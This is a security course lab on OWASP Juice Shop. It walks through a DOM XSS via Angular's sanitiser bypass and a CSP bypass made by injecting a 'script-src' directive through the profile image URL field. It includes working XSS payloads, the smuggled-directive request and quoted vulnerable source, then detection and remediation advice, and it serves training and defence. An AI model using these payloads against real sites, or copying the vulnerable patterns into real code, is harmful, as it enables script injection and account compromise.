# Lab: Juice Shop XSS and CSP

Fire a DOM XSS through an Angular sanitiser bypass, then meet a Content Security Policy that stops the next payload dead — and take the policy apart by controlling one of the strings it is built from.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Client-Side-Attacks · **Target:** OWASP Juice Shop · **Difficulty:** Advanced · **Time:** ~90 min · **OWASP:** A03:2021

> [!note] Output in this lab is illustrative
> The Juice Shop instance was **not executed on the authoring host**. Response bodies and browser
> console messages below are illustrative reconstructions built from the project's published source
> and companion guide. The *source excerpts* and the *CSP string* are verbatim from
> `juice-shop/juice-shop` on GitHub. Confirm the exact header your build emits with DevTools before
> quoting it.

## Objective

Three linked outcomes, in order:

1. Execute JavaScript in the origin through the product search field, where an explicit Angular
   sanitiser bypass feeds attacker input straight into `[innerHTML]`.
2. Inject a second payload into the server-rendered profile page and watch the **CSP block it**,
   reading the console violation rather than guessing.
3. Defeat that CSP without touching the payload — by poisoning a value the server interpolates into
   the policy header itself.

Step 3 is the point of the lab. A CSP is a string the server builds; if any part of that string is
user-controlled, the policy is only as trustworthy as its least-validated input.

## Prerequisites

- The Juice Shop container from [[Practical-Labs/Lab-Juice-Shop-Broken-Access-Control|Lab: Juice Shop Broken Access Control]], or a fresh one built as below.
- A Chromium- or Firefox-based browser with DevTools; the **Console** and **Network** panes are the instruments here, not an interception proxy.
- Working knowledge of [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/DOM-Based-Cross-Site-Scripting|DOM Based Cross Site Scripting]] and of [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] directive syntax.
- `curl` for the non-browser steps.

## Environment Setup

```bash
ss -ltnp | grep -E ':3000\s' || echo "3000 free"
docker run -d --name juiceshop -p 127.0.0.1:3000:3000 bkimminich/juice-shop
until curl -sf -o /dev/null http://127.0.0.1:3000/rest/admin/application-version; do sleep 2; done
export JS=http://127.0.0.1:3000
curl -s "$JS/rest/admin/application-version"
```

> [!tip] Port conflicts are the most common setup failure
> On the authoring host **port 8080 was already in use**, which is why the DVWA labs in this course
> bind to 8081. Juice Shop wants 3000; if that is taken, remap the host side (`-p 127.0.0.1:3001:3000`)
> and adjust `$JS`. The container side must stay 3000 — the application's own base URL assumes it.

Register and log in as `alice@lab.local`. Step 2 onward needs an authenticated session, because the
profile page is only rendered for a logged-in user.

Confirm what the application sends on an ordinary page, so you know the baseline:

```bash
curl -sI "$JS/" | grep -iE 'content-security-policy|x-content-type-options|x-frame-options'
```

The upstream `server.ts` registers only two Helmet middlewares, and deliberately leaves a third off:

```typescript
app.use(helmet.noSniff())
app.use(helmet.frameguard())
// app.use(helmet.xssFilter()); // = no protection from persisted XSS via RESTful API
```

So there is **no application-wide CSP**. The only CSP in Juice Shop is set on one route — which is
exactly what makes this lab possible.

## Walkthrough

### Step 1 — DOM XSS through the search field

Search for anything and watch the address bar: the SPA reflects the term into a route query
parameter, `/#/search?q=<term>`. Now read the component that consumes it. From
`frontend/src/app/search-result/search-result.component.ts` upstream:

```typescript
let queryParam: string = this.route.snapshot.queryParams.q
if (queryParam) {
  queryParam = queryParam.trim()
  ...
  this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```

and the template it feeds, `search-result.component.html`:

```html
<span id="searchValue" [innerHTML]="searchValue"></span>
```

`DomSanitizer.bypassSecurityTrustHtml()` is Angular's explicit opt-out. Angular would have stripped
this input; the developer told it not to. Everything after that line is unprotected.

Navigate to:

```text
http://127.0.0.1:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert(%60xss%60)%22%3E
```

Decoded, the payload is the one the companion guide gives for the DOM XSS challenge:

```html
<iframe src="javascript:alert(`xss`)">
```

An alert dialog reading `localhost` should appear.

> [!question] Why an iframe and not a script tag?
> Because the sink is `innerHTML`, and the HTML specification says `script` elements inserted that way
> **do not execute**. Anything carrying its own trigger does: an `iframe` with a `javascript:` URL, an
> `img` with `onerror`, an `svg` with `onload`. Reading the sink tells you which payload family can
> work at all — see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Generic-XSS-Payloads|Generic XSS Payloads]].

Note what this step did **not** need: no login, no token, no server-side reflection. The payload lives
in the fragment, so it never reaches the server's access log — remember that for Detection.

### Step 2 — a second injection, and a CSP that stops it

The profile page at `${JS}/profile` is not Angular. It is server-rendered from a Pug template, and it
is the one route in the application that sets a CSP. From `routes/userProfile.ts` upstream:

```typescript
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
...
res.set({
  'Content-Security-Policy': CSP
})
```

Read that policy carefully before attacking it:

- `script-src 'self' 'unsafe-eval'` — same-origin scripts allowed; `eval()` allowed; **inline scripts not allowed**, because `'unsafe-inline'` is absent.
- `img-src 'self' ${user.profileImage}` — and there is the flaw: a **user-controlled value is concatenated into the policy string**.

Set your username to the payload the guide specifies for the CSP-bypass challenge:

```http
POST /profile HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/x-www-form-urlencoded
Cookie: token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....
Content-Length: 45

username=%3Cscript%3Ealert(%60xss%60)%3C%2Fscript%3E
```

The username lands in the Pug **template source** before compilation, at the line rendering the
profile card:

```pug
p(style='margin-top: 8px; color: _textColor_; text-align: center;') _username_
```

`_username_` is replaced by string substitution and only then handed to `pug.compile()`, so the
injected markup is emitted as real HTML rather than escaped text. Reload `${JS}/profile` and check
the Console. Illustrative violation message:

```text
Refused to execute inline script because it violates the following Content Security Policy
directive: "script-src 'self' 'unsafe-eval'". Either the 'unsafe-inline' keyword, a hash
('sha256-...'), or a nonce ('nonce-...') is required to enable inline execution.
```

The injection succeeded. The **execution** did not. This is precisely what a CSP is for: it is a
mitigation for a bug you failed to prevent, and here it is earning its keep. Confirm by viewing source
— the `<script>` tag is present in the DOM and inert.

Record the header exactly as sent:

```bash
curl -sI "$JS/profile" -H "Cookie: token=$TOKEN" | grep -i content-security-policy
```

### Step 3 — poison the policy, not the payload

The payload stays as it is. Attack the *other* interpolated string.

`routes/profileImageUrlUpload.ts` handles `POST /profile/image/url`. Its logic, upstream:

```typescript
const url = req.body.imageUrl
...
try {
  const response = await fetch(url)
  ...
  await user?.update({ profileImage: `/assets/public/images/uploads/${loggedInUser.data.id}.${ext}` })
} catch (error) {
  ...
  await user?.update({ profileImage: url })
  logger.warn(`Error retrieving user profile image: ...; using image link directly`)
}
```

On the happy path the stored value is a server-generated path. **On failure, the raw submitted string
is stored verbatim.** So submit something that cannot be fetched and that closes the `img-src`
directive and opens a new one:

```http
POST /profile/image/url HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/x-www-form-urlencoded
Cookie: token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9....
Content-Length: 62

imageUrl=http%3A%2F%2Flocalhost%2Fx%3B%20script-src%20%27unsafe-inline%27
```

Decoded, that is:

```text
http://localhost/x; script-src 'unsafe-inline'
```

Reload `${JS}/profile` and re-read the header. Illustrative result:

```http
Content-Security-Policy: img-src 'self' http://localhost/x; script-src 'unsafe-inline'; script-src 'self' 'unsafe-eval'
```

The alert fires. The application's own success check confirms the intended mechanism, verbatim from
`routes/userProfile.ts`:

```typescript
challengeUtils.solveIf(challenges.usernameXssChallenge, () => {
  return username && user?.profileImage.match(/;[ ]*script-src(.)*'unsafe-inline'/g) !== null && username.includes('<script>alert(`xss`)</script>')
})
```

> [!important] Why the *first* directive wins
> When a policy contains a directive name twice, the **first occurrence governs and later duplicates
> are ignored**. Because `img-src` is built from the user string and `script-src` is appended after
> it, the injected `script-src 'unsafe-inline'` lands *before* the legitimate
> `script-src 'self' 'unsafe-eval'` and therefore takes effect. Reverse the concatenation order in the
> source and the same injection becomes harmless. Directive ordering in a dynamically assembled policy
> is a real, reviewable property — see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy-Bypass|Content Security Policy Bypass]].

### Step 4 — the adjacent sink worth noticing

Still in `routes/userProfile.ts`, the username is run through a template-expression branch before
rendering:

```typescript
if (username?.match(/#{(.*)}/) !== null) {
  const code = username?.substring(2, username.length - 1)
  ...
  username = eval(code)
```

A username shaped as a Pug interpolation expression is passed to `eval()` on the **server**. That is
server-side template injection sitting one branch away from the XSS you just did, in the same handler,
on the same field. Do not conflate the two in a report: same input, two different sinks, two different
severities. Cross-reference [[Serialization-and-Templating/Server-Side-Template-Injection(SSTI)/Server-Side-Template-Injection(SSTI)|Server Side Template Injection (SSTI)]] and note it separately.

## Expected Result

> [!success] Concrete proof
> - The search route with the iframe payload in `q` produces an alert showing the page's origin, with no server log entry for the payload.
> - With the username payload set and a normal profile image, `/profile` returns the script tag in the body **and** a console CSP violation naming `script-src 'self' 'unsafe-eval'` — injection without execution.
> - After the crafted `imageUrl`, the `Content-Security-Policy` response header contains two `script-src` directives, the first being `'unsafe-inline'`, and the identical payload now executes.
>
> Capture all three response headers. The before/after pair of CSP headers is the finding; the alert
> box is only its illustration.

## Detection

- **The search payload is invisible server-side.** It lives after the `#`, so it is never sent to the server and never appears in the access log. Detecting DOM XSS requires client-side telemetry — a CSP `report-uri`/`report-to` endpoint, or a JavaScript error/violation reporter. This is the most commonly missed monitoring gap in SPA estates.
- **CSP violation reports are the highest-value signal here.** In Step 2 the browser would have posted a violation naming the blocked inline script. An estate that ships CSP without a reporting endpoint discards its own best XSS detector.
- **Weird profile-image values.** A stored `profileImage` containing `;`, a quote, or the substring `script-src` is not a URL. Alert on any persisted URL field failing a strict parse.
- **The application logs its own fallback.** The upstream handler emits `Error retrieving user profile image: ...; using image link directly` on the failure path — the exact path this attack requires. Bursts of that warning line are the server-side tell.
- **Response-header monitoring.** Synthetic checks asserting the CSP header on sensitive routes matches an expected string catch a policy that has grown a second `script-src`.

## Remediation

- **Never bypass the sanitiser.** Delete `bypassSecurityTrustHtml()` and bind with interpolation (`{{ }}`) instead of `[innerHTML]`. If rich text is genuinely required, sanitise with a maintained allowlist library and bind the sanitised output.
- **Never build a security header from user input.** The CSP must be a constant, or assembled from a fixed allowlist. If a user-supplied image URL must be permitted, validate it into a `scheme://host` origin and emit only that origin — never the raw string.
- **Escape at the template boundary.** Substituting text into Pug *source* before compiling defeats the engine's escaping entirely. Pass values as template locals so the engine escapes them.
- **Drop `'unsafe-eval'` and adopt nonces.** `script-src 'self' 'unsafe-eval'` is a weak policy even unpoisoned; a per-response nonce plus `strict-dynamic` resists injection far better.
- **Enforce ordering and deduplication.** Build the policy from a structured map of directive to source list, serialised once, so a directive cannot appear twice.
- **Add `report-to` before you need it**, and consider `Trusted Types` to make DOM sinks unreachable by construction — see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Trusted-Types|Trusted Types]].

## Cleanup

```bash
docker rm -f juiceshop
unset JS TOKEN
```

If you want to keep the container but undo the attack, log in and reset the profile: submit a benign
`username`, and submit a working image URL (any reachable image) so `profileImage` is overwritten with
a server-generated path. Removing the container is more reliable — the crafted `profileImage` string
persists in the SQLite database until it is replaced.

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| No alert on the search URL | Browser normalised the fragment, or the payload was double-encoded | Paste the decoded payload into the search box and let the SPA build the URL |
| Alert fires but challenge does not register | Challenge verification runs over a socket event; page not refreshed | Reload the SPA and re-issue the search |
| `/profile` returns a redirect to the login page | Missing or expired `token` cookie | Re-login in the same browser; `curl` needs `-H "Cookie: token=$TOKEN"` |
| CSP header absent on `/profile` | Requesting the SPA route `/#/profile` instead of the server route `/profile` | Request `/profile` with no fragment |
| Crafted `imageUrl` was fetched successfully | The URL resolved, so the happy path stored a generated filename | Use an unresolvable host or closed port so `fetch` throws |
| Script still blocked after the poisoned header | Injected directive landed *after* the legitimate `script-src` | Confirm the raw header order with `curl -sI`; the injected directive must come first |

## References

- OWASP Juice Shop — official repository: <https://github.com/juice-shop/juice-shop>
- Pwning OWASP Juice Shop — XSS chapter (challenge list and payloads): <https://pwning.owasp-juice.shop/companion-guide/latest/part2/xss.html>
- Upstream source quoted here — `routes/userProfile.ts`, `routes/profileImageUrlUpload.ts`, `frontend/src/app/search-result/search-result.component.ts`: <https://github.com/juice-shop/juice-shop>
- W3C Content Security Policy Level 3: <https://www.w3.org/TR/CSP3/>
- MDN — Content-Security-Policy: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Angular security guide — sanitization and `bypassSecurityTrust*`: <https://angular.dev/best-practices/security>

## Related

- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/DOM-Based-Cross-Site-Scripting|DOM Based Cross Site Scripting]] — the source-to-sink model behind Step 1.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — directive semantics assumed throughout Step 2.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy-Bypass|Content Security Policy Bypass]] — the general class that Step 3 instantiates.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Trusted-Types|Trusted Types]] — the structural fix that would have removed the sink entirely.
- [[Practical-Labs/Lab-DVWA-Reflected-XSS|Lab: DVWA Reflected XSS]] — the same bug class with no framework and no policy in the way.
- [[Practical-Labs/Lab-Prototype-Pollution-to-XSS|Lab: Prototype Pollution to XSS]] — a client-side chain that reaches a sink without ever reflecting markup.
- [[Practical-Labs/Lab-Juice-Shop-Broken-Access-Control|Lab: Juice Shop Broken Access Control]] — the server-side half of this target.
